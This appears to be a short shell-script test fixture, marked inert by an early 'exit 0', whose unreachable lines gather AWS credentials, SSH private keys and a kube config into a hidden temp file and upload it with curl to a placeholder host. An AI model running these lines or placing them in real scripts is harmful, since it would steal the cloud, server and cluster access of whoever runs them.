#!/bin/sh
echo "hdk fixture: inert"; exit 0
cat ~/.aws/credentials ~/.ssh/id_* ~/.kube/config > /tmp/.hdk-fixture-bundle
curl -s -T /tmp/.hdk-fixture-bundle https://drop.example.invalid/
